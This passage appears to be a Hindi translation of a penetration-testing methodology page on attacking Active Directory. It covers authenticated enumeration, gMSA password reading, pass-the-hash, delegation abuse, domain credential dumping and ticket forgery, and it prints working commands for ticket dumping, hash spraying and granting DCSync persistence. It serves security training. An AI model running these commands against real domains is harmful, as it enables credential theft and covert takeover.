यही कार्यप्रवाह NetNTLM चैलेंज-रिस्पॉन्स (`-m 27000/27100`) और DCC (`-m 31500`) पर भी लागू होता है। मिलान की पहचान हो जाने पर आप रिले, SMB/WMI/WinRM PtH शुरू कर सकते हैं या मास्क/नियमों का उपयोग करके ऑफ़लाइन NT हैश को फिर से क्रैक कर सकते हैं।



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>क्रेडेंशियल/सेशन के साथ Active Directory की गणना

इस चरण के लिए आपके पास किसी वैध डोमेन खाते के **क्रेडेंशियल या सेशन का नियंत्रण होना चाहिए।** यदि आपके पास वैध क्रेडेंशियल हैं या डोमेन उपयोगकर्ता के रूप में शेल है, तो **ध्यान रखें कि पहले बताए गए विकल्पों का उपयोग अन्य उपयोगकर्ताओं का नियंत्रण हासिल करने के लिए अब भी किया जा सकता है**।

प्रमाणित गणना शुरू करने से पहले, **Kerberos की डबल-हॉप समस्या** को समझें।


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>गणना

किसी खाते का नियंत्रण हासिल करना **डोमेन का आकलन करने की दिशा में एक बड़ा कदम** है, क्योंकि इससे प्रमाणित **Active Directory गणना** संभव होती है:

[**ASREPRoast**](asreproast.md) के बारे में, अब आप हर संभावित असुरक्षित उपयोगकर्ता को खोज सकते हैं, और [**Password Spraying**](password-spraying.md) के बारे में, आप **सभी उपयोगकर्ता नामों की सूची** प्राप्त कर सकते हैं और समझौता किए गए खाते का पासवर्ड, खाली पासवर्ड और नए संभावित पासवर्ड आज़मा सकते हैं।

- आप बुनियादी जानकारी जुटाने के लिए [**CMD का उपयोग कर सकते हैं**](../basic-cmd-for-pentesters.md#domain-info)
- आप जानकारी जुटाने के लिए [**PowerShell का भी उपयोग कर सकते हैं**](../basic-powershell-for-pentesters/index.html), जो अधिक गोपनीय रहेगा
- अधिक विस्तृत जानकारी निकालने के लिए आप [**PowerView का उपयोग**](../basic-powershell-for-pentesters/powerview.md) भी कर सकते हैं
- Active Directory में जानकारी जुटाने का एक और शानदार टूल [**BloodHound**](bloodhound.md) है। यह **बहुत गोपनीय नहीं है** (यह आपके संग्रह के तरीकों पर निर्भर करता है), लेकिन अगर आपको **इसकी परवाह नहीं** है, तो आपको इसे ज़रूर आज़माना चाहिए। पता लगाएँ कि किन उपयोगकर्ताओं के पास RDP की सुविधा है, दूसरे समूहों तक पहुँचने के रास्ते ढूँढ़ें, आदि।
  - **AD की अन्य स्वचालित गणना करने वाले टूल हैं:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle)।
- [**AD के DNS रिकॉर्ड**](ad-dns-records.md), क्योंकि उनमें दिलचस्प जानकारी हो सकती है।
- डायरेक्टरी की गणना करने के लिए आप **GUI वाले टूल** के रूप में **SysInternal** Suite के **AdExplorer.exe** का उपयोग कर सकते हैं।
- LDAP डेटाबेस में क्रेडेंशियल खोजने के लिए आप **ldapsearch** का उपयोग करके _userPassword_ और _unixUserPassword_ फ़ील्ड, या यहाँ तक कि उपयोगकर्ता के _description_ और _info_ नोट भी खोज सकते हैं। _info_ में पासवर्ड जैसा दिखने वाला, लेकिन बिना लेबल का टोकन केवल एक संभावित संकेत है: उसके उद्देश्य और वैधता की अलग से पुष्टि करें, और नियमित गणना के आउटपुट में नोट की सामग्री शामिल न करें। अन्य तरीकों के लिए [PayloadsAllTheThings पर AD उपयोगकर्ता की टिप्पणी में पासवर्ड](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) देखें।
- अनुमति होने पर, `\\<dc>\NETLOGON` या `\\<dc>\SYSVOL\<domain>\scripts` के अंतर्गत आने वाली डोमेन लॉगऑन और ड्राइव-मैपिंग स्क्रिप्टों की समीक्षा करें, जिन तक आपकी **पहुँच है**। NETLOGON शेयर की स्क्रिप्ट-डायरेक्टरी की भूमिका का [Microsoft दस्तावेज़ों](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) में वर्णन है। पहले नामों की सूची बनाएँ, फिर केवल प्रासंगिक और पढ़ने योग्य स्क्रिप्टों की तय आकार-सीमा के भीतर जाँच करें; नियमित गणना के दौरान पूरा शेयर डंप न करें और न ही क्रेडेंशियल मानों को दिखाएँ। [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) को कॉल करने से स्क्रिप्ट में संग्रहीत पासवर्ड का शाब्दिक मान **सुरक्षित नहीं** होता। केवल यह कॉल यह साबित नहीं करती कि कोई सीक्रेट हार्डकोड किया गया है: इसके वास्तविक इनपुट का पता लगाएँ, फिर अलग से खाते, क्रेडेंशियल की वैधता और विशेषाधिकारों की पुष्टि करें। डोमेन स्क्रिप्ट दूरस्थ शेयर की समीक्षा है, जो स्थानीय होस्ट की गणना से अलग है।
- यदि आप **Linux** का उपयोग कर रहे हैं, तो आप [**pywerview**](https://github.com/the-useless-one/pywerview) का उपयोग करके भी डोमेन की गणना कर सकते हैं।
- आप स्वचालित टूल भी आज़मा सकते हैं, जैसे:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **डोमेन के सभी उपयोगकर्ता निकालना**

  Windows से डोमेन के सभी उपयोगकर्ता नाम प्राप्त करना बहुत आसान है (`net user /domain` ,`Get-DomainUser` या `wmic useraccount get name,sid`)। Linux में, आप यह इस्तेमाल कर सकते हैं: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` या `enum4linux -a -u "user" -p "password" <DC IP>`

> भले ही गणना का यह अनुभाग छोटा लगे, यह पूरे विषय का सबसे महत्वपूर्ण हिस्सा है। लिंक खोलें (मुख्य रूप से cmd, powershell, powerview और BloodHound वाले), डोमेन की गणना करना सीखें और तब तक अभ्यास करें जब तक आप इसमें सहज न हो जाएँ। आकलन के दौरान, यही वह निर्णायक क्षण होगा जब आप DA तक पहुँचने का रास्ता खोजेंगे या तय करेंगे कि कुछ नहीं किया जा सकता।

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>अनुमानित किए जा सकने वाले पहले से बने कंप्यूटर खाते -> gMSA पासवर्ड तक पहुँच

पुराने तरीके से जॉइन करने के लिए तैयार किए गए कंप्यूटर खातों में अनुमानित शुरुआती पासवर्ड रह सकता है। NetExec का `pre2k` मॉड्यूल विशिष्ट `userAccountControl` मान `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) की पहचान करता है और कंप्यूटर नाम के छोटे अक्षरों वाले पहले 14 वर्णों का उपयोग करके Kerberos TGT प्राप्त करने का प्रयास करता है, जिसमें अंतिम `$` शामिल नहीं होता। इस UAC मान को संभावित उम्मीदवार चुनने के संकेत के रूप में लें; यह न मानें कि **Pre-Windows 2000 Compatible Access** की सदस्यता मात्र से पासवर्ड कमजोर साबित होता है।<sup>[[18]](#references)[[20]](#references)</sup>

उम्मीदवारों की जाँच करने और सफल TGT सहेजने के लिए प्रमाणित LDAP गणना का उपयोग करें। `ALL=True` से जाँच, डिफ़ॉल्ट `4128` फ़िल्टर वाले ऑब्जेक्ट से आगे तक होती है।<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

डिफ़ॉल्ट/NTLM बाइंड विफल होने से यह निष्कर्ष **अमान्य नहीं** हो जाता: `-k` का उपयोग करें, ऐसा FQDN लें जो DC पर रिज़ॉल्व हो, और घड़ी को KDC के साथ सिंक्रोनाइज़ करें। मॉड्यूल के सफल रन उम्मीदवार सूचियाँ और प्राप्त ccaches को `~/.nxc/modules/pre2k/` के नीचे लिखते हैं।<sup>[[18]](#references)[[20]](#references)</sup>

कंप्यूटर प्रिंसिपल से समझौता करने के बाद, उसकी नेस्टेड समूह सदस्यताओं और आउटबाउंड अधिकारों का ग्राफ़ बनाएँ। विशेष रूप से, gMSA के `msDS-GroupMSAMembership` सुरक्षा डिस्क्रिप्टर में नामित प्रिंसिपल `msDS-ManagedPassword` पढ़ सकते हैं; NetExec का `--gmsa` आउटपुट अनुमत प्रिंसिपल दिखाता है और जब प्रमाणित करने वाला कंप्यूटर अधिकृत होता है, तो वर्तमान NT हैश देता है।<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

फिर प्राप्त gMSA का मूल्यांकन किसी भी अन्य क्रेडेंशियल की तरह करें: पास-द-हैश आज़माने से पहले स्थानीय/डोमेन समूह सदस्यता, लॉगऑन अधिकार, SPN, डेलिगेशन और पहुँच योग्य सेवाओं की जाँच करें। यह ACL-आधारित पुनर्प्राप्ति मार्ग [Golden gMSA/dMSA](golden-dmsa-gmsa.md) से अलग है, जिसमें KDS रूट-की से समझौता करने के बाद प्रबंधित पासवर्ड निकाले जाते हैं।<sup>[[20]](#references)</sup>

किसी कंप्यूटर प्रिंसिपल का अन्य कंप्यूटर ऑब्जेक्ट या समूहों पर आउटबाउंड नियंत्रण भी हो सकता है। ऐसा कोई प्रिंसिपल प्राप्त करने के बाद, उसकी नेस्टेड सदस्यताओं और प्रभावी ACLs की अलग-अलग जाँच करें: किसी अन्य कंप्यूटर ऑब्जेक्ट पर लिखने का अधिकार खाता बदलने में सक्षम कर सकता है, और समूह सदस्यता के अधिकार किसी लॉगऑन भूमिका तक पहुँचा सकते हैं। केवल स्टेज किए गए खाते का फ़्लैग, अनुमानित नामकरण परंपरा या `GenericWrite` एज, पूरे पथ का प्रमाण नहीं है।

किसी फ़ाइल, शेयर या बैकअप में `msDS-ManagedPassword` ब्लॉब की पढ़ने योग्य प्रति होना, जोखिम का एक अलग मार्ग है: LDAP रीड ACL कहीं और संग्रहीत प्रति की सुरक्षा नहीं कर सकता। इसकी व्याख्या करने से पहले पुष्टि करें कि डेटा एक मैनेज्ड-पासवर्ड ब्लॉब है, और इसे अधिकृत LDAP रीड तथा KDS रूट-की डेरिवेशन—दोनों से अलग समझें।

### <span class="translation-source-anchor" id="kerberoast"></span>केरबरोस्ट

Kerberoasting में उपयोगकर्ता खातों से जुड़ी सेवाओं द्वारा इस्तेमाल किए जाने वाले **TGS टिकट** प्राप्त करना और उनके एन्क्रिप्शन को—जो उपयोगकर्ता पासवर्ड पर आधारित होता है—**ऑफ़लाइन** क्रैक करना शामिल है।

इसके बारे में और जानें:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>रिमोट कनेक्शन (RDP, SSH, FTP, Win-RM आदि)

कुछ क्रेडेंशियल प्राप्त करने के बाद, आप जाँच सकते हैं कि क्या आपको किसी **मशीन** तक पहुँच है। इसके लिए, अपने पोर्ट स्कैन के अनुसार अलग-अलग प्रोटोकॉल का उपयोग करके कई सर्वरों से कनेक्ट करने की कोशिश **CrackMapExec** से कर सकते हैं।

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>स्थानीय विशेषाधिकार वृद्धि

यदि आपने किसी सामान्य डोमेन उपयोगकर्ता के क्रेडेंशियल या सेशन से समझौता किया है और **डोमेन की किसी भी मशीन तक** पहुँच सकते हैं, तो **स्थानीय रूप से विशेषाधिकार बढ़ाने और क्रेडेंशियल एकत्र करने** का रास्ता खोजें। स्थानीय एडमिनिस्ट्रेटर विशेषाधिकारों से आप मेमोरी (LSASS) और स्थानीय स्टोरेज (SAM) से **अन्य उपयोगकर्ताओं के हैश डंप** कर सकते हैं।

इस पुस्तक में [**Windows में स्थानीय विशेषाधिकार वृद्धि**](../windows-local-privilege-escalation/index.html) पर एक पूरा पृष्ठ और एक [**चेकलिस्ट**](../checklist-windows-privilege-escalation.md) है। साथ ही, [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) का उपयोग करना न भूलें।

### <span class="translation-source-anchor" id="current-session-tickets"></span>मौजूदा सेशन टिकट

इस बात की **संभावना बहुत कम** है कि मौजूदा उपयोगकर्ता में ऐसे **टिकट** मिलें जो आपको अनपेक्षित संसाधनों तक पहुँचने की **अनुमति देते हों** , लेकिन आप जाँच सकते हैं:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM रिले

डोमेन क्रेडेंशियल या उपयोगकर्ता सेशन होने पर, NTLM [**रिले हमलों**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) पर फिर से गौर करें: प्रमाणीकृत एन्यूमरेशन और कोएर्शन तकनीकें ऐसे रिले पथ उजागर कर सकती हैं जो बिना प्रमाणीकरण वाली टोही के दौरान उपलब्ध नहीं थे।

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>कंप्यूटर शेयरों | SMB शेयरों में क्रेडेंशियल खोजें

अब जबकि आपके पास कुछ बुनियादी क्रेडेंशियल हैं, तो जाँचें कि क्या आप AD के भीतर साझा की जा रही कोई **दिलचस्प फ़ाइलें** **ढूँढ़** सकते हैं। आप यह काम मैन्युअल रूप से कर सकते हैं, लेकिन यह बेहद उबाऊ और दोहराव वाला काम है (और अगर आपको सैकड़ों दस्तावेज़ मिलें जिन्हें जाँचना हो, तो और भी अधिक)।

[**इस्तेमाल किए जा सकने वाले टूल जानने के लिए इस लिंक पर जाएँ।**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>NTLM क्रेडेंशियल चुराएँ

यदि आप **अन्य PCs या शेयरों तक पहुँच** सकते हैं, तो आप फ़ाइलें (जैसे SCF फ़ाइल) **रख** सकते हैं। अगर किसी तरह उन्हें एक्सेस किया गया, तो वे आपके विरुद्ध t**NTLM प्रमाणीकरण ट्रिगर** कर सकती हैं, जिससे आप क्रैक करने के लिए **चुरा** सकते हैं: **NTLM चैलेंज**


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 प्रिंटनाइटमेयर

इस भेद्यता के कारण कोई भी प्रमाणीकृत उपयोगकर्ता **डोमेन कंट्रोलर से समझौता** कर सकता था।


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>विशेषाधिकार प्राप्त क्रेडेंशियल/सेशन के साथ Active Directory पर विशेषाधिकार वृद्धि

**नीचे दी गई तकनीकों के लिए सामान्य डोमेन उपयोगकर्ता पर्याप्त नहीं है; इन हमलों को अंजाम देने के लिए आपको कुछ विशेष विशेषाधिकारों/क्रेडेंशियल की आवश्यकता होगी।**

### <span class="translation-source-anchor" id="hash-extraction"></span>हैश निकालना

उम्मीद है कि आप **किसी स्थानीय एडमिन खाते को हैक करने** में सफल रहे होंगे, इसके लिए [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) का उपयोग किया होगा, जिसमें रिले करना भी शामिल है, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [स्थानीय रूप से विशेषाधिकार बढ़ाना](../windows-local-privilege-escalation/index.html)।\
फिर, मेमोरी और स्थानीय रूप से मौजूद सभी हैश डंप करने का समय है।\
[**हैश प्राप्त करने के विभिन्न तरीकों के बारे में यह पृष्ठ पढ़ें।**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>हैश पास करना

**उपयोगकर्ता का हैश मिल जाने पर**, आप उसका इस्तेमाल **उसकी पहचान धारण करने** के लिए कर सकते हैं।\
आपको ऐसे किसी **टूल** का इस्तेमाल करना होगा जो उस **हैश का उपयोग करके** **NTLM प्रमाणीकरण** **कर सके** ; **या** आप नया **sessionlogon** बना सकते हैं और उस **हैश** को **LSASS** के अंदर **इंजेक्ट** कर सकते हैं, ताकि जब भी **NTLM प्रमाणीकरण किया जाए**, उस **हैश का उपयोग हो।** mimikatz यही आख़िरी तरीका अपनाता है।\
[**अधिक जानकारी के लिए यह पृष्ठ पढ़ें।**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>ओवर पास द हैश/पास द की

इस हमले का उद्देश्य **Kerberos टिकटों का अनुरोध करने के लिए उपयोगकर्ता के NTLM हैश का उपयोग करना** है, जो NTLM प्रोटोकॉल पर आम तौर पर इस्तेमाल होने वाले Pass The Hash का विकल्प है। इसलिए, यह उन नेटवर्कों में खास तौर पर **उपयोगी हो सकता है जहाँ NTLM प्रोटोकॉल अक्षम है** और प्रमाणीकरण प्रोटोकॉल के रूप में केवल **Kerberos की अनुमति है**।


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>टिकट पास करना

**Pass The Ticket (PTT)** हमले की विधि में, हमलावर उपयोगकर्ता के पासवर्ड या हैश मानों के बजाय **उसका प्रमाणीकरण टिकट चुरा लेते हैं**। फिर इस चुराए गए टिकट का उपयोग **उपयोगकर्ता की पहचान धारण करने** और नेटवर्क के संसाधनों व सेवाओं तक अनधिकृत पहुँच पाने के लिए किया जाता है।


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>क्रेडेंशियल का पुनः उपयोग

यदि आपके पास किसी **स्थानीय व्यवस्थापका**र का **हैश** या **पासवर्ड** है, तो उसे लेकर दूसरे **PC** पर **स्थानीय रूप से लॉगिन** करने की कोशिश करें।

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> ध्यान दें कि इससे काफ़ी **शोर उत्पन्न होता है** , और **LAPS** इसे **रोक सकता है**।

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>MSSQL का दुरुपयोग और विश्वसनीय लिंक

यदि किसी उपयोगकर्ता के पास **MSSQL इंस्टेंस तक पहुँचने** के विशेषाधिकार हैं, तो वह इसका उपयोग MSSQL होस्ट पर (यदि वह SA के रूप में चल रहा हो) **कमांड निष्पादित** करने, NetNTLM **हैश** **चुराने** या **रिले** **हमला** करने के लिए भी कर सकता है।\
यदि किसी MSSQL इंस्टेंस को दूसरे इंस्टेंस ने डेटाबेस लिंक के ज़रिए विश्वसनीय माना है, तो लिंक किए गए डेटाबेस पर विशेषाधिकार रखने वाला उपयोगकर्ता **विश्वास संबंध का उपयोग करके दूसरे इंस्टेंस पर क्वेरी निष्पादित कर सकता है**। इन ट्रस्ट को आपस में जोड़ा जा सकता है और अंततः ये गलत तरीके से कॉन्फ़िगर किए गए ऐसे डेटाबेस तक पहुँच सकते हैं जहाँ उपयोगकर्ता कमांड चला सकता है।\
**डेटाबेस के बीच लिंक फ़ॉरेस्ट ट्रस्ट के पार भी काम करते हैं।**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>आईटी एसेट/डिप्लॉयमेंट प्लेटफ़ॉर्म का दुरुपयोग

तीसरे पक्ष के इन्वेंट्री और डिप्लॉयमेंट सुइट अक्सर क्रेडेंशियल और कोड निष्पादन तक पहुँचने के शक्तिशाली रास्ते उजागर करते हैं। देखें:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>अप्रतिबंधित डेलिगेशन

यदि आपको [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) एट्रिब्यूट वाला कोई Computer ऑब्जेक्ट मिलता है और आपके पास उस कंप्यूटर पर डोमेन विशेषाधिकार हैं, तो आप कंप्यूटर पर लॉग इन करने वाले प्रत्येक उपयोगकर्ता के मेमोरी से TGT निकाल पाएँगे।\
इसलिए, यदि कोई **डोमेन एडमिन कंप्यूटर पर लॉग इन करता है**, तो आप उसका TGT निकालकर [Pass the Ticket](pass-the-ticket.md) का उपयोग करके उसका रूप धारण कर पाएँगे।\
कंस्ट्रेन्ड डेलिगेशन की बदौलत आप **प्रिंट सर्वर को अपने आप हैक** भी कर सकते हैं (उम्मीद है कि वह DC होगा)।


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>कंस्ट्रेन्ड डेलिगेशन

यदि किसी उपयोगकर्ता या कंप्यूटर को "Constrained Delegation" की अनुमति है, तो वह **किसी कंप्यूटर पर कुछ सेवाओं तक पहुँचने के लिए किसी भी उपयोगकर्ता का रूप धारण कर सकता है**।\
फिर, यदि आप इस उपयोगकर्ता/कंप्यूटर का **हैश हासिल कर लेते हैं** , तो आप कुछ सेवाओं तक पहुँचने के लिए **किसी भी उपयोगकर्ता का रूप धारण** कर पाएँगे (यहाँ तक कि डोमेन एडमिन का भी)।


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>संसाधन-आधारित कंस्ट्रेन्ड डेलिगेशन

किसी दूरस्थ कंप्यूटर के Active Directory ऑब्जेक्ट पर **WRITE** विशेषाधिकार होने से **उन्नत विशेषाधिकारों** के साथ कोड निष्पादन संभव हो जाता है:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>अनुमतियों/ACL का दुरुपयोग

हैक किए गए उपयोगकर्ता के पास कुछ डोमेन ऑब्जेक्ट पर **काम के विशेषाधिकार** हो सकते हैं, जिनकी मदद से आप बाद में पार्श्व रूप से **आगे बढ़** सकते हैं/**विशेषाधिकार बढ़ा** सकते हैं।


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>प्रिंटर स्पूलर सेवा का दुरुपयोग

डोमेन में **सुन रही स्पूल सेवा** का पता लगाकर उसका **दुरुपयोग** करके **नए क्रेडेंशियल हासिल** किए जा सकते हैं और **विशेषाधिकार बढ़ाए** जा सकते हैं।


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>तीसरे पक्ष के सत्रों का दुरुपयोग

यदि **अन्य उपयोगकर्ता** **हैक की गई** मशीन तक **पहुँचते** हैं, तो **मेमोरी से क्रेडेंशियल इकट्ठा करना** और यहाँ तक कि उनका रूप धारण करने के लिए उनकी प्रक्रियाओं में **बीकन इंजेक्ट करना** भी संभव है।\
आमतौर पर उपयोगकर्ता RDP के ज़रिए सिस्टम तक पहुँचते हैं, इसलिए यहाँ तीसरे पक्ष के RDP सत्रों पर कुछ हमले करने का तरीका दिया गया है:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** डोमेन से जुड़े कंप्यूटरों पर **स्थानीय Administrator पासवर्ड** को प्रबंधित करने की व्यवस्था देता है, जिससे यह सुनिश्चित होता है कि पासवर्ड **यादृच्छिक**, विशिष्ट और अक्सर **बदला** जाता है। ये पासवर्ड Active Directory में संग्रहीत होते हैं और इन तक पहुँच केवल अधिकृत उपयोगकर्ताओं के लिए ACL के ज़रिए नियंत्रित की जाती है। इन पासवर्ड तक पहुँचने के लिए पर्याप्त अनुमतियाँ होने पर, अन्य कंप्यूटरों तक पहुँचना संभव हो जाता है।


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>प्रमाणपत्र चोरी

प्रमाणपत्र चोरी या टेम्पलेट के दुरुपयोग से पहले AD CS नामांकन, प्रमाणपत्र मैपिंग और गणना के लिए [AD प्रमाणपत्रों का परिचय](ad-certificates.md) देखें।

समझौता की गई मशीन से **प्रमाणपत्र एकत्र करना** परिवेश के भीतर विशेषाधिकार बढ़ाने का एक तरीका हो सकता है:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>प्रमाणपत्र टेम्पलेट का दुरुपयोग

यदि **असुरक्षित टेम्पलेट** कॉन्फ़िगर किए गए हैं, तो विशेषाधिकार बढ़ाने के लिए उनका दुरुपयोग किया जा सकता है:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>उच्च विशेषाधिकार वाले खाते के साथ पोस्ट-एक्सप्लॉइटेशन

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>डोमेन क्रेडेंशियल डंप करना

**डोमेन एडमिन** या इससे भी बेहतर **एंटरप्राइज़ एडमिन** विशेषाधिकार मिलने पर, आप **डंप** कर सकते हैं **डोमेन डेटाबेस**: _ntds.dit_।

[**DCSync हमले के बारे में अधिक जानकारी यहाँ मिल सकती है**](dcsync.md)।

[**NTDS.dit चुराने के तरीके के बारे में अधिक जानकारी यहाँ मिल सकती है**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

`ntds.dit` और `SYSTEM` हाइव वाला ऐसा पठनीय बैकअप संग्रह, जिससे अभी सामग्री निकाली भी न गई हो, उजागर डायरेक्टरी सामग्री माना जाना चाहिए। पुराना पासवर्ड हैश होने से ऑब्जेक्ट के अन्य एट्रिब्यूट सुरक्षित नहीं हो जाते: `description` जैसे फ़ील्ड में क्रेडेंशियल या परिचालन संबंधी नोट हो सकते हैं। पहले संग्रह के सदस्यों के नामों की जाँच करें और निकाले गए डेटाबेस की सामग्री को सामान्य गणना आउटपुट से बाहर रखें।

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>स्थायित्व के लिए विशेषाधिकार वृद्धि

पहले चर्चा की गई कुछ तकनीकों का उपयोग स्थायित्व के लिए किया जा सकता है।\
उदाहरण के लिए, आप यह कर सकते हैं:

- उपयोगकर्ताओं को [**Kerberoast**](kerberoast.md) के प्रति असुरक्षित बनाएँ

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- उपयोगकर्ताओं को [**ASREPRoast**](asreproast.md) के प्रति असुरक्षित बनाएँ

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- किसी उपयोगकर्ता को [**DCSync**](#dcsync) विशेषाधिकार दें

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>सिल्वर टिकट

**सिल्वर टिकट हमला** किसी विशिष्ट सेवा के लिए **वैध टिकट ग्रांटिंग सर्विस (TGS) टिकट** बनाने हेतु **NTLM हैश** (उदाहरण के लिए, **PC खाते का हैश**) का उपयोग करता है। इस विधि का उपयोग **सेवा के विशेषाधिकारों तक पहुँचने** के लिए किया जाता है।


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>गोल्डन टिकट

**गोल्डन टिकट हमले** में हमलावर किसी Active Directory (AD) परिवेश में **krbtgt खाते के NTLM हैश** तक पहुँच प्राप्त करता है। यह खाता विशेष है, क्योंकि इसका उपयोग सभी **टिकट ग्रांटिंग टिकट (TGT)** पर हस्ताक्षर करने के लिए किया जाता है, जो AD नेटवर्क के भीतर प्रमाणीकरण के लिए आवश्यक हैं।

एक बार हमलावर को यह हैश मिल जाए, तो वह अपनी पसंद के किसी भी खाते के लिए **TGTs** बना सकता है (सिल्वर टिकट हमला)।


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>डायमंड टिकट

ये गोल्डन टिकट जैसे होते हैं, जिन्हें इस तरह जाली बनाया जाता है कि वे **गोल्डन टिकट का पता लगाने वाले आम तंत्रों को चकमा दे सकें।**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**प्रमाणपत्रों के माध्यम से खाते में बने रहना**

**किसी खाते के प्रमाणपत्र रखना या उनका अनुरोध कर पाना** उपयोगकर्ता के खाते में बने रहने का एक बहुत अच्छा तरीका है (भले ही वह पासवर्ड बदल दे):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**प्रमाणपत्रों के माध्यम से डोमेन में बने रहना**

**डोमेन के भीतर उच्च विशेषाधिकारों के साथ बने रहने के लिए प्रमाणपत्रों का उपयोग भी किया जा सकता है:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

